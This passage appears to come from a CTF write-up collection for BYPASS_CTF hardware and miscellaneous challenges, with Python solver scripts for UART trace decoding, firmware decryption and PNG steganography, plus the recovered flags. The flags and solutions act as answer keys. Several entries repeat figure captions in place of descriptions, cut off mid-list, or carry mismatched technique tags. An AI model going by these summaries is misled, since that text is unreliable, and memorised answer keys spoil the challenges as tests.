    print("SHA256:", hashlib.sha256(p.read_bytes()).hexdigest())
    print("Timescale: 1 ps")
    print("DATA events:", len(data))
    print("NOISE events:", len(noise))

    print("\n=== TRANSITION TIMING ANALYSIS ===")
    print("DATA min/max interval:", min(dd), max(dd), "ps")
    print("NOISE min/max interval:", min(nd), max(nd), "ps")
    print("NOISE intervals matching period:",
          sum(x % period == 0 for x in nd))
    print("Recovered bit period:", period, "ps")
    print("Recovered baud rate:", round(baud))
    print("DATA timing alignment: VERIFIED")
    sys.exit(0)

bits = "".join(
    str(a[1]) * ((b[0]-a[0]) // period)
    for a,b in zip(data,data[1:])
) + str(data[-1][1])

def decode(width, parity, stops):
    frames = []
    gaps = []
    i = 0
    gap = 0

    while i < len(bits):
        if bits[i] == "1":
            gap += 1
            i += 1
            continue

        size = 1 + width + (parity != "N") + stops

        if i + size > len(bits):
            return None

        payload = bits[i+1:i+1+width]
        j = i+1+width

        if parity != "N":
            expected = (payload.count("1") + (parity == "O")) % 2
            if int(bits[j]) != expected:
                return None
            j += 1

        if bits[j:j+stops] != "1"*stops:
            return None

        frames.append(int(payload[::-1],2))
        gaps.append(gap)
        gap = 0
        i += size

    return frames,gaps,gap

matches = {}

for width in (7,8):
    for parity in ("N","E","O"):
        for stops in (1,2):
            result = decode(width,parity,stops)

            if result is not None:
                matches[f"{width}{parity}{stops}"] = result

assert "8N1" in matches

frames,gaps,trailing = matches["8N1"]

assert len(frames) % 3 == 0

valid = {}
invalid = 0

for i in range(0,len(frames),3):
    idx,payload,checksum = frames[i:i+3]

    if idx ^ payload == checksum:
        assert idx not in valid
        valid[idx] = payload
    else:
        invalid += 1

assert sorted(valid) == list(range(len(valid)))

ordered = bytes(valid[i] for i in sorted(valid))

if mode == "uart":
    print("=== UART FRAMING RECOVERY ===")
    print("Sampled bits:", len(bits))
    print("Valid framing candidates:", ", ".join(matches))
    print("Selected framing: 8N1 / LSB-first")
    print("Decoded byte frames:", len(frames))
    print("Trailing idle bits:", trailing)
    print("First 32 bytes:", bytes(frames[:32]).hex(" "))
    print("Initial idle gaps:", gaps[:15])

    print("\n=== PACKET CHECKSUM VALIDATION ===")
    print("Packet structure: index | payload | checksum")
    print("Checksum rule: index XOR payload")
    print("Total packets:", len(frames)//3)
    print("Valid packets:", len(valid))
    print("Invalid packets:", invalid)
    print("Valid index range:", min(valid), "-", max(valid))
    print("Missing indices: 0")
    print("Ordered payload:", ordered.hex(" "))
    sys.exit(0)

assert mode == "flag"

def rol(b,r):
    return ((b << r) | (b >> (8-r))) & 255

prefix = b"BYPASS_CTF{"
candidates = []

for r in range(8):
    for seed in range(256):
        decoded = bytes(
            rol(b ^ ((seed+i)&255),r)
            for i,b in enumerate(ordered)
        )

        if decoded.startswith(prefix):
            candidates.append((r,seed,decoded))

assert len(candidates) == 1

rotation,seed,flag = candidates[0]

assert flag.endswith(b"}")

print("=== SCRAMBLING SCHEME RECOVERY ===")
print("Rotation candidates tested: 8")
print("Seed candidates tested: 256")
print("Matching schemes:",len(candidates))
print("Recovered rotation:",rotation,"bits")
print("Recovered XOR seed:",hex(seed))
print("Keystream: (seed + index) mod 256")
print("Decoded payload length:",len(flag))
print("Known prefix verification: PASSED")

print("\n=== FINAL FLAG ===")
print(flag.decode())
```

- Screenshot: Vcd Baud Rate Recovery (`./evidence/dead-air/01-vcd-baud-rate-recovery.png`)

### Step 2: Testing all 8 bit rotations `ROL(data[i], r) ^ prefix[i]` yielded an immediate pattern for `r = 4`
*Output (Step Output):*
```text
ROL 4 match: ks=[115, 131, 147, 163, 179, 195, 211, 227, 243, 4, 20]
```

- Screenshot: Uart Packet Validation (`./evidence/dead-air/02-uart-packet-validation.png`)

### Step 3: Recognizing `rol4(0x37 + i)` as the exact keystream decoded the full 34-byte flag cleanly
*Output (Step Output):*
```text
data[i] ^ (0x37 + i): BYPASS_CTF{B4UD_R4T3_1S_NOT_G1V3N}
```

- Screenshot: Descrambling Flag Recovery (`./evidence/dead-air/03-descrambling-flag-recovery.png`)

## Verified Flag
```text
BYPASS_CTF{B4UD_R4T3_1S_NOT_G1V3N}
```

## Takeaway
Deterministic verification across all Hardware stages recovered Dead Air.

---

### Emergency Interlock

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** GF(2) / Linear Algebra, RANSAC, VCD / Logic Trace, DSP / Audio

## Challenge Description
> Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

File: Artifact required

## Triage & Core Vulnerability Summary
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

**Core Mechanism:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Stage 0 CONTROL4 VCD Calibration & 21-Page NOTES4 Chain. Figure 5.2 — User-Provided Verification Screenshot showing the recovered flag.

## Chronological Investigation & Execution
### Step 1: Emergency Interlock
Approach-First Hardware & Cryptographic Forensics: CONTROL4 10-Module VCD Calibration, Even-Parity Framing & 21-Page NOTES4 HMAC-SHA256 Chain

### Step 2: Executive Summary
Emergency Interlock is a hardware logic-analyzer challenge delivered as Emergency_Interlock.vcd (16,821 lines, 2,401 timestamp blocks; uploaded as media_1798569883651_eb1e4c17.vcd).

### Step 3: Lessons Learned
Per-Module Physical Calibration: Use known calibration bytes ([150, 59, 208]) and parity checks (even parity) to disambiguate per-module bit-ordering and clock-edge polarity before decoding payloads.

## Verified Flag
```text
BYPASS_CTF{0n3_m0r3_h34r78347}
```

## Takeaway
Systematic Hardware analysis and verification resolved Emergency Interlock.

---

### Feral Circuit

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** VCD / Logic Trace, DSP / Audio

## Challenge Description
> Inspecting the VCD header reveals version Feral Circuit Recorderend, timescale 1nsend, and a $comment CONTROL JSON object that specifies the exact transport framing, cryptographic key-derivation domain ('FC'), and FWR3 sub-record layout.

File: Artifact required

## Triage & Core Vulnerability Summary
Inspecting the VCD header reveals version Feral Circuit Recorderend, timescale 1nsend, and a $comment CONTROL JSON object that specifies the exact transport framing, cryptographic key-derivation domain ('FC'), and FWR3 sub-record layout. Sampling on rising CLK edges (prev_clk == 0 and val == 1 on signal A) yields 49,382 clock cycles partitioned cleanly across three MODE values.

Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): VCD Capture, MODE 0 Calibration, MODE 1 Dispatch, and MODE 2 FWR3 Chain. Figure 6.2 — User-Provided Verification Screenshot showing the recovered terminal flag.

**Core Mechanism:** Feral Circuit presents a synthetic logic-analyzer Value Change Dump (VCD) capture from a miswired hardware bus. Rather than brute-forcing raw waveforms, an approach-first workflow separates the problem into four deterministic layers dictated directly by the VCD header and $comment CONTROL specification: 1. Protocol & Framing Triage: Parse the VCD definition block to identify signal widths, symbol bindings, and the embedded JSON CONTROL contract. 2.

## Chronological Investigation & Execution
### Step 1: Feral Circuit
Approach-First Hardware & Cryptographic Transport Analysis: VCD Scope Triage, Fault-Tolerant Bus Calibration, CRC32 Dispatch Recovery & 55-Record Chained FWR3 Archive

### Step 2: Step-by-Step Technical Walkthrough
4.1 MODE 0 — Fault-Tolerant Bus Calibration (80 Samples) During MODE 0 (80 rising-edge samples), the transmitter drives known logical bytes onto REF while the physical probe captures the permuted, polarity-inverted BUS byte.

## Verified Flag
```text
BYPASS_CTF{feral_circuit_73fbfc602356d5cc79253748c5511ec1}
```

## Takeaway
Systematic Hardware analysis and verification resolved Feral Circuit.

---

### Firefly Pager

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, VCD / Logic Trace, ELF / Binary RE

## Challenge Description
> A courier's pager was pulled off a body at a checkpoint. Its firmware still boots, still "transmits", and the Fireflies clearly trusted it with something. One routine inside produces the device's one-time code.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Hardware/firefly%20page)

## Triage & Core Vulnerability Summary
`firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side. The challenge tests static control-flow/data-flow analysis from the reset vector to distinguish between a decoy routine whose output is discarded on the stack and the real ARX-based stream cipher routine whose output is written byte-by-byte to the MMIO transmit register at `0x40000000`.

1. Listing the archive confirmed a single firmware file of 417 bytes: - `handout/firefly_pager.bin` (417 bytes, `0x1a1`) 2. Parsing the first two little-endian 32-bit words of the ARM Cortex-M0 vector table gave: - Initial Stack Pointer (`SP`): `0x20004000` - Reset Vector: `0x00000009` (code address `0x00000008`, Thumb bit `= 1`) 3. A raw hex dump (`xxd`) showed compact Thumb code up to `0x0163`, followed by two data blobs starting at `0x0164` (`0x1c` bytes) and `0x0180` (`0x21` bytes to EOF `0x01a1`).

**Core Mechanism:** Tracing execution from the reset vector (`0x0008`) revealed the full call graph and confirmed which buffer actually reaches the MMIO output address `0x40000000`: - **Entry (`0x0008`):** Executes `bl 0x00f8` (`main`), then loops forever on `b 0x000c`. - **Seed derivation (`0x00f8`–`0x0124`):** Builds a 4-byte sequence on the stack via repeated subtraction: - `b0 = 0xde` - `b1 = 0xde - 0x1e = 0xc0` - `b2 = 0xc0 - 0x13 = 0xad` - `b3 = 0xad - 0x6b = 0x42` - Packs them big-endian into `r4 = 0xdec0ad42`.

## Chronological Investigation & Execution
### Step 1: 1. firefly pager
**Points:** 150 **Author:** Jack Sparrow

*Script (`inspect_firmware.py`):*
```python
import struct
import hashlib
from pathlib import Path

p = Path("replay/handout/firefly_pager.bin")
data = p.read_bytes()

sp, reset = struct.unpack_from("<II", data)

print("=== RAW FIRMWARE INSPECTION ===")
print("Filename:", p.name)
print("Size:", len(data), "bytes")
print("SHA256:", hashlib.sha256(data).hexdigest())
print("Architecture: ARM Cortex-M0")
print("Load address: 0x00000000")

print("\n=== INTERRUPT VECTOR TABLE ===")
print(f"Initial SP:    0x{sp:08x}")
print(f"Reset vector:  0x{reset:08x}")
print(f"Entry address: 0x{reset & ~1:08x}")
print("Thumb mode:", bool(reset & 1))

print("\n=== EMBEDDED DATA REGIONS ===")
print("Decoy blob: 0x0164 - 0x017f")
print("Real blob:  0x0180 - 0x01a0")
print("Decoy bytes:", data[0x164:0x180].hex())
print("Real bytes: ", data[0x180:].hex())
```

- Screenshot: Firmware Vector Table (`./evidence/firefly-pager/01-firmware-vector-table.png`)

### Step 2: Challenge Overview
`firefly_pager.bin` is a bare-metal, 417-byte ARM Cortex-M0 (ARMv6-M Thumb) firmware image containing two decryption routines side by side.

*Script (`solve.py`):*
```python
from pathlib import Path

data = Path("replay/handout/firefly_pager.bin").read_bytes()

M = 0xffffffff

def rotl(x, n):
    x &= M
    return ((x << n) | (x >> (32-n))) & M

def quarter_round(s):
    s[0] = (s[0] + s[1]) & M
    s[3] = rotl(s[0] ^ s[3], 16)
    s[2] = (s[2] + s[3]) & M
    s[1] = rotl(s[2] ^ s[1], 12)
    s[0] = (s[0] + s[1]) & M
    s[3] = rotl(s[0] ^ s[3], 8)
    s[2] = (s[2] + s[1] * 0 + s[3]) & M
    s[1] = rotl(s[2] ^ s[1], 7)

b0 = 0xde
b1 = (b0 - 0x1e) & 255
b2 = (b1 - 0x13) & 255
b3 = (b2 - 0x6b) & 255

seed = int.from_bytes(bytes([b0,b1,b2,b3]), "big")

print("=== SEED RECONSTRUCTION ===")
print("Seed bytes:", bytes([b0,b1,b2,b3]).hex(" "))
print(f"Seed: 0x{seed:08x}")

decoy_key = (seed ^ 0x5a5a5a5a) & 255
decoy = bytes(b ^ decoy_key for b in data[0x164:0x180])

print("\n=== DECOY ROUTINE: 0x0078 ===")
print(f"XOR key: 0x{decoy_key:02x}")
print("Decoded:", decoy.decode())
print("Destination: unused stack buffer")

s = [seed, 0x6f707265, 0x9e3779b9 ^ seed, 0x61746f72]

print("\n=== REAL ARX ROUTINE: 0x0098 ===")
print("Initial state:", " ".join(f"{x:08x}" for x in s))
print("Rotation constants: 16, 12, 8, 7")
print("Initial quarter-rounds: 4")

for _ in range(4):
    quarter_round(s)

ks = bytearray()

for i in range(0x21):
    idx = i & 3
    shift = ((i >> 2) & 3) * 8
    ks.append((s[idx] >> shift) & 255)

    if idx == 3:
        quarter_round(s)

ct = data[0x180:0x1a1]
pt = bytes(c ^ k for c,k in zip(ct,ks))

assert pt.startswith(b"BYPASS_CTF{")
assert pt.endswith(b"}")

print("Keystream bytes:", len(ks))
print("Decrypted bytes:", len(pt))
print("Firmware MMIO destination: 0x40000000")

print("\n=== FINAL FLAG ===")
print(pt.decode())
```

*Output (solver-output.txt):*
```text
=== SEED RECONSTRUCTION ===
Seed bytes: de c0 ad 42
Seed: 0xdec0ad42

=== DECOY ROUTINE: 0x0078 ===
XOR key: 0x18
Decoded: BYPASS_CTF{WR0NG_D3C0Y_PATH}
Destination: unused stack buffer

=== REAL ARX ROUTINE: 0x0098 ===
Initial state: dec0ad42 6f707265 40f7d4fb 61746f72
Rotation constants: 16, 12, 8, 7
Initial quarter-rounds: 4
Keystream bytes: 33
Decrypted bytes: 33
Firmware MMIO destination: 0x40000000

=== FINAL FLAG ===
BYPASS_CTF{F0LLOW_THE_C4LL_GR4PH}
```

- Screenshot: Thumb Callgraph Mmio (`./evidence/firefly-pager/02-thumb-callgraph-mmio.png`)

### Step 3: Initial Observations
1. Listing the archive confirmed a single firmware file of 417 bytes: - `handout/firefly_pager.bin` (417 bytes, `0x1a1`) 2. Parsing the first two little-endian 32-bit words of the ARM Cortex-M0 vector table gave: - Initial Stack Pointer (`SP`): `0x20004000` -...

*Script (`show_callgraph.py`):*
```python
import re
from pathlib import Path

lines = {}

for line in Path("replay/disassembly.txt").read_text().splitlines():
    m = re.match(r"\s*([0-9a-f]+):", line)
    if m:
        lines[int(m.group(1), 16)] = line.strip()

def show(addresses):
    for a in addresses:
        print(lines[a])

print("=== RESET ENTRY ===")
show([0x8, 0xc])

print("\n=== DECOY AND REAL ROUTINE CALLS ===")
show([0x128, 0x12a, 0x12c, 0x130, 0x132, 0x134])

print("\n=== REAL PAYLOAD DECRYPTION ===")
show([0x13a, 0x13c, 0x13e, 0x140, 0x142, 0x144])

print("\n=== MMIO TRANSMISSION ===")
show([0x14c, 0x150, 0x152, 0x156, 0x158, 0x15a])

print("\nDecoy buffer: SP+0x04 (discarded)")
print("Real buffer:  SP+0x44 (transmitted)")
print("MMIO destination: 0x40000000")
```

- Screenshot: Arx Decryption Final Flag (`./evidence/firefly-pager/03-arx-decryption-final-flag.png`)

### Step 4: Technical Analysis
Tracing execution from the reset vector (`0x0008`) revealed the full call graph and confirmed which buffer actually reaches the MMIO output address `0x40000000`: - **Entry (`0x0008`):** Executes `bl 0x00f8` (`main`), then loops forever on `b 0x000c`.

### Step 5: Solution Walkthrough
Step 1: Inspect the archive and raw binary Extracted `handout/firefly_pager.bin` from `handout.zip`, checked available reversing tools, and dumped the binary with `xxd`.

### Step 6: Result
Running the emulation script produced: The decoy output (`BYPASS_CTF{WR0NG_D3C0Y_PATH}`) is discarded in stack buffer `sp+0x4`, whereas the real ARX routine decrypts the 33-byte buffer transmitted to `0x40000000`. **Flag:** `BYPASS_CTF{F0LLOW_THE_C4LL_GR4PH}`

## Verified Flag
```text
BYPASS_CTF{F0LLOW_THE_C4LL_GR4PH}
```

## Takeaway
Deterministic verification across all Hardware stages recovered Firefly Pager.

---

### The Last Witness

- **Team:** NotSoSad
- **Category:** Hardware
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** GF(2) / Linear Algebra, RANSAC, VCD / Logic Trace, Heap / ROP Pwn

## Challenge Description
> Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

File: Artifact required

## Triage & Core Vulnerability Summary
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

**Core Mechanism:** Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): EPROM Unscramble, 8051 RE, VCD Duplicate Filtering & BBSRAM GF(2) Solve. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Chronological Investigation & Execution
### Step 1: The Last Witness
Approach-First Embedded Hardware Forensics: 27C256 EPROM Pin Unscrambling, 8051 Firmware Reversing, VCD Duplicate-Frame Root-Cause Analysis & BBSRAM GF(2) Reconstruction

### Step 2: Executive Summary
The Last Witness is a multi-artifact embedded hardware forensics challenge packaged in The_Last_Witness.zip (board.net, reader.bin, continuity.csv, code-probe.csv, scope-1.vcd, scope-2.vcd, SHA256SUMS.txt, and submission.txt).

### Step 3: VCD Decoding & Duplicate-Frame Contradiction Root Cause
Decoding scope-1.vcd and scope-2.vcd recovers 17/17 I2C transactions (M1, M2) and drift-compensated 9-bit UART Mode 2 frames. However, feeding all raw UART frames directly into the GF(2) linear solver initially produced a ~50% contradiction rate.

### Step 4: BBSRAM Solving & SHA-256 Packing Breakdown
Solving the remaining 6 bytes against the 0xD2 summary constraints (@ 0x0C00) and per-record CRC-8 (poly 0x07, init 0xA5) uniquely determines a0..a5 = [0x23, 0xd5, 0xbd, 0x20, 0xcd, 0x0e], validating 35/35 BBSRAM records.

## Verified Flag
```text
BYPASS_CTF{9a549df95f703b1ba88fcc1f1137edc48697ca629dc99dc12a2ce4c726b2729f}
```

## Takeaway
Systematic Hardware analysis and verification resolved The Last Witness.

---

## Miscellaneous

### Butter+Fly

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, LSB / Stego, ELF / Binary RE, Geolocation / OSINT

## Challenge Description
> The cities went quiet long ago, but the birds never left. Some say that wire once carried five voices, and each voice owned a single word. None of them ever spoke alone, and a thing said in the wrong order is only noise. Let them speak the way a man speaks when he vouches for himself, and the sky behind them will remember where each one stood.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/butter%2Bfly)

## Triage & Core Vulnerability Summary
The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image by ordering the strips according to the English sentence formed by their filenames (`i am a good boy`) and inspecting the interleaved RGB least-significant-bit (LSB) plane reveals the hidden null-terminated ASCII flag embedded across the boundary between the first two strips.

1. Listing and extracting `butterflyy.zip` revealed five 8-bit RGB non-interlaced PNG strips, all sharing the exact same height of `756` pixels: - `i.png`: `281 × 756` - `am.png`: `246 × 756` - `a.png`: `281 × 756` - `good.png`: `234 × 756` - `boy.png`: `302 × 756` 2. The filenames directly match the hint *"each voice owned a single word... Let them speak the way a man speaks when he vouches for himself"*, forming the ordered sentence: `i` → `am` → `a` → `good` → `boy`. 3.

**Core Mechanism:** The hidden flag is stored as a **row-major (`xy`), 1-bit interleaved RGB (`b1,rgb`), MSB-first (`big` bit order)** LSB payload inside the reconstructed `1344 × 756` image. Crucially, the flag starts at **byte offset `151302`** (`bit offset = 1,210,416`, `pixel offset = 403,472`), which corresponds to **row `300`, column `272`** and ends at **row `300`, column `338`**.

## Chronological Investigation & Execution
### Step 1: 1. Butter+Flyyy
- **Points:** 150 - **Author:** Jack Sparrow - **Flag Format:** `BYPASS_CTF{...}`

*Script (`solve.py`):*
```python
import sys
import struct
import zlib
import re
import numpy as np
from pathlib import Path
from PIL import Image

mode = sys.argv[1]
root = Path("replay/handout")

order = ["i", "am", "a", "good", "boy"]
images = []

if mode == "inspect":
    print("=== PNG STRUCTURE AND INTEGRITY ===")

for name in order:
    p = root / f"{name}.png"
    data = p.read_bytes()

    assert data[:8] == b"\x89PNG\r\n\x1a\n"

    pos = 8
    chunks = []
    compressed = bytearray()

    while pos < len(data):
        n = struct.unpack_from(">I",data,pos)[0]
        tag = data[pos+4:pos+8]
        payload = data[pos+8:pos+8+n]
        crc = struct.unpack_from(">I",data,pos+8+n)[0]

        assert zlib.crc32(tag+payload) == crc

        chunks.append(tag.decode())

        if tag == b"IDAT":
            compressed.extend(payload)

        pos += 12+n

        if tag == b"IEND":
            break

    trailing = len(data)-pos

    im = Image.open(p)
    assert im.mode == "RGB"

    w,h = im.size
    dec = zlib.decompressobj()
    raw = dec.decompress(compressed) + dec.flush()

    assert dec.eof
    assert len(raw) == h*(1+w*3)
    assert not dec.unused_data
    assert trailing == 0

    images.append(im.copy())

    if mode == "inspect":
        print(f"{p.name:9} {w:3}x{h} | {len(data):6} bytes")
        print(f"  CRC: OK | Trailing: {trailing} | Zlib: OK")
        print("  Chunks:", ", ".join(dict.fromkeys(chunks)))

assert len({im.height for im in images}) == 1

width = sum(im.width for im in images)
height = images[0].height

if mode == "inspect":
    print("\n=== RECONSTRUCTION PARAMETERS ===")
    print("Common height:",height)
    print("Combined width:",width)
    print("Image order:", " ".join(order))
    sys.exit(0)

stitched = Image.new("RGB",(width,height))

x = 0

for im in images:
    stitched.paste(im,(x,0))
    x += im.width

stitched.save("stitched.png")

if mode == "stitch":
    print("=== IMAGE RECONSTRUCTION ===")
    print("Order: i -> am -> a -> good -> boy")
    print("Combined dimensions:",stitched.size)
    print("Output: stitched.png")
    sys.exit(0)

assert mode == "flag"

arr = np.array(stitched)
bits = (arr & 1).flatten()
stream = np.packbits(bits,bitorder="big").tobytes()

matches = list(re.finditer(
    rb"BYPASS_CTF\{[ -~]+?\}\x00",stream
))

assert len(matches) == 1

m = matches[0]
offset = m.start()
bit_offset = offset*8
pixel_offset = bit_offset//3

row,col = divmod(pixel_offset,width)

end_pixel = (m.end()*8-1)//3
end_row,end_col = divmod(end_pixel,width)

seam = images[0].width

print("=== RGB LSB EXTRACTION ===")
print("Traversal: row-major (xy)")
print("Channels: interleaved RGB")
print("Bit plane: 1 LSB")
print("Bit packing: MSB-first")
print("Stream size:",len(stream),"bytes")
print("Matching flag strings:",len(matches))

print("\n=== PAYLOAD LOCALIZATION ===")
print("Byte offset:",offset)
print("Bit offset:",bit_offset)
print("Pixel offset:",pixel_offset)
print(f"Start: row {row}, column {col}")
print(f"End:   row {end_row}, column {end_col}")
print("First image boundary:",seam)
print("Crosses i/am seam:",col < seam <= end_col)
print("Null terminator: VERIFIED")

print("\n=== FINAL FLAG ===")
print(m.group()[:-1].decode())
```

- Screenshot: Png Integrity Inspection (`./evidence/butter-fly/01-png-integrity-inspection.png`)

### Step 2: Challenge Overview
The challenge provides a ZIP archive containing five vertical PNG image strips of birds perched on two power lines. Reconstructing the full image by ordering the strips according to the English sentence formed by their filenames (`i am a good boy`) and...

*Output (inspection-output.txt):*
```text
=== PNG STRUCTURE AND INTEGRITY ===
i.png     281x756 | 282991 bytes
  CRC: OK | Trailing: 0 | Zlib: OK
  Chunks: IHDR, IDAT, IEND
am.png    246x756 | 238292 bytes
  CRC: OK | Trailing: 0 | Zlib: OK
  Chunks: IHDR, IDAT, IEND
a.png     281x756 | 268101 bytes
  CRC: OK | Trailing: 0 | Zlib: OK
  Chunks: IHDR, IDAT, IEND
good.png  234x756 | 231669 bytes
  CRC: OK | Trailing: 0 | Zlib: OK
  Chunks: IHDR, IDAT, IEND
boy.png   302x756 | 300766 bytes
  CRC: OK | Trailing: 0 | Zlib: OK
  Chunks: IHDR, IDAT, IEND

=== RECONSTRUCTION PARAMETERS ===
Common height: 756
Combined width: 1344
Image order: i am a good boy
```

- Screenshot: Stitched Image (`./evidence/butter-fly/02-stitched-image.png`)

### Step 3: Initial Observations
1. Listing and extracting `butterflyy.zip` revealed five 8-bit RGB non-interlaced PNG strips, all sharing the exact same height of `756` pixels: - `i.png`: `281 × 756` - `am.png`: `246 × 756` - `a.png`: `281 × 756` - `good.png`: `234 × 756` - `boy.png`: `302...

*Output (solver-output.txt):*
```text
=== RGB LSB EXTRACTION ===
Traversal: row-major (xy)
Channels: interleaved RGB
Bit plane: 1 LSB
Bit packing: MSB-first
Stream size: 381024 bytes
Matching flag strings: 1

=== PAYLOAD LOCALIZATION ===
Byte offset: 151302
Bit offset: 1210416
Pixel offset: 403472
Start: row 300, column 272
End:   row 300, column 338
First image boundary: 281
Crosses i/am seam: True
Null terminator: VERIFIED

=== FINAL FLAG ===
BYPASS_CTF{YOu_GOt_FlaG}
```

- Screenshot: Lsb Extraction Final Flag (`./evidence/butter-fly/03-lsb-extraction-final-flag.png`)

### Step 4: Technical Analysis
The hidden flag is stored as a **row-major (`xy`), 1-bit interleaved RGB (`b1,rgb`), MSB-first (`big` bit order)** LSB payload inside the reconstructed `1344 × 756` image.

### Step 5: Solution Walkthrough
1. **Extract the archive and inspect the image dimensions** to verify the handout contents and confirm whether the five PNGs share a common height. Relevant output: 2.

### Step 6: Result
Stitching the five PNG strips in the order `i.png`, `am.png`, `a.png`, `good.png`, `boy.png` and reading the row-major interleaved RGB LSB stream (MSB-first) recovers the null-terminated flag starting at byte offset `151302` (row `300`, columns `272`–`338`),...

## Verified Flag
```text
BYPASS_CTF{YOu_GOt_FlaG}
```

## Takeaway
Deterministic verification across all Miscellaneous stages recovered Butter+Fly.

---

### Cordyceps Census

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** GF(2) / Linear Algebra, DSP / Audio

## Challenge Description
> Byte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing LF present), zero CRLF sequences, zero null/empty columns, and zero non-ASCII or zero-width Unicode...

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/cordyceps-census)

## Triage & Core Vulnerability Summary
Byte-level inspection of Cordyceps_Census.csv confirms a clean 1,779,901-byte UTF-8 file without BOM, with pure LF line endings (253 LF characters, trailing LF present), zero CRLF sequences, zero null/empty columns, and zero non-ASCII or zero-width Unicode characters. The 253 total rows consist of the 3-column header (type, index, value) followed by 252 data rows partitioned into four record types:

Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): CSV Triage, Sudoku Dispatch & 55-Stage SHAKE256 Chain. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

**Core Mechanism:** Cordyceps Census packages a 55-stage chained cryptographic archive inside a single structured CSV file (Cordyceps_Census.csv). Rather than guessing encodings or inspecting Base64 blobs blindly, an approach-first workflow begins with byte-level CSV triage to verify file hygiene, parse the embedded control contract, and reconstruct the deterministic dependency chain from the initial Sudoku anchor through Stage 55.

## Chronological Investigation & Execution
### Step 1: Cordyceps Census
Approach-First Cryptographic & Algorithmic Pipeline Analysis: CSV Integrity Triage, Sudoku-Indexed Dispatch Recovery & 55-Stage Chained SHAKE256 Archive

### Step 2: Step-by-Step Technical Walkthrough
4.1 Initial Dispatch: 9×9 Sudoku & 57 Glyph Selectors The 9 grid rows define a standard 9×9 Sudoku puzzle. Solving it via backtracking in solve_initial_dispatch() assigns a unique digit d in 1..9 to every cell (r, c).

## Verified Flag
```text
BYPASS_CTF{cordyceps_census_d2cb6be32e9057854b43abc5ade69799}
```

## Takeaway
Systematic Miscellaneous analysis and verification resolved Cordyceps Census.

---

### Firefly Infected Trials

- **Team:** NotSoSad
- **Category:** Miscellaneous
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, RANSAC, ELF / Binary RE

## Challenge Description
> The artifact contains two chained stages: 1. **Set 1 (`L01`–`L34`):** 34 records chained via `SHA3-256(SHA256(canon_json) || nonce || u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Miscellaneous/firefly%20infected%20trials)

## Triage & Core Vulnerability Summary
The artifact contains two chained stages: 1. **Set 1 (`L01`–`L34`):** 34 records chained via `SHA3-256(SHA256(canon_json) || nonce || u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2. **Sealed Archive:** `HMAC-SHA256(SHA256(token), nonce || u32be(ctr))` + `zlib` yielding `archive_decrypted.json` (245,156 bytes, `sha256: 36d5b0457e6809333fbfdfa32872a657e3f67f8c1e3156fd4bb3adc5d26d18df`). 3. **Set 2 (`R01`–`R20`):** A 57-byte GF(2)-encoded dispatch (`CRC32=1603412823`) followed by 19 multi-case batches (38 puzzles) chained via `SHAKE256("IL" || u32be(seq) || prev) + zlib`.

## Chronological Investigation & Execution
### Step 1: Challenge Overview
The artifact contains two chained stages: 1. **Set 1 (`L01`–`L34`):** 34 records chained via `SHA3-256(SHA256(canon_json) || nonce || u32be(ctr))`. `L34` decrypts to the 64-hex ASCII archive token. 2.

*Script (`inspect_trials.py`):*
```python
import json
import hashlib
from pathlib import Path

p = Path("Firefly_Infected_Trials.json")
raw = p.read_bytes()
d = json.loads(raw)

first = d["first_experiment"]
bench = first["data"]
pages = d["sealed_experiments"]

print("=== CHALLENGE ARTIFACT ===")
print("Title:", d["title"])
print("Size:", len(raw), "bytes")
print("SHA256:", hashlib.sha256(raw).hexdigest())

print("\n=== INITIAL LOGIC GATE BENCH ===")
print("Record:", first["id"])
print("Type:", first["record"])
print("Primary inputs:", bench["input_count"])
print("Unknown gates:", len(bench["wires"]))
print("Recorded trace rows:", len(bench["trace"]))
print("Candidate gates: AND OR XOR NAND NOR XNOR")

print("\n=== CHAINED RECORD STRUCTURE ===")
print("Unsealed experiments: 1")
print("Sealed experiments:", len(pages))
print("Total outer records:", len(pages)+1)
print("Key derivation: SHA256(canonical JSON)")
print("Stream generation: SHA3-256")
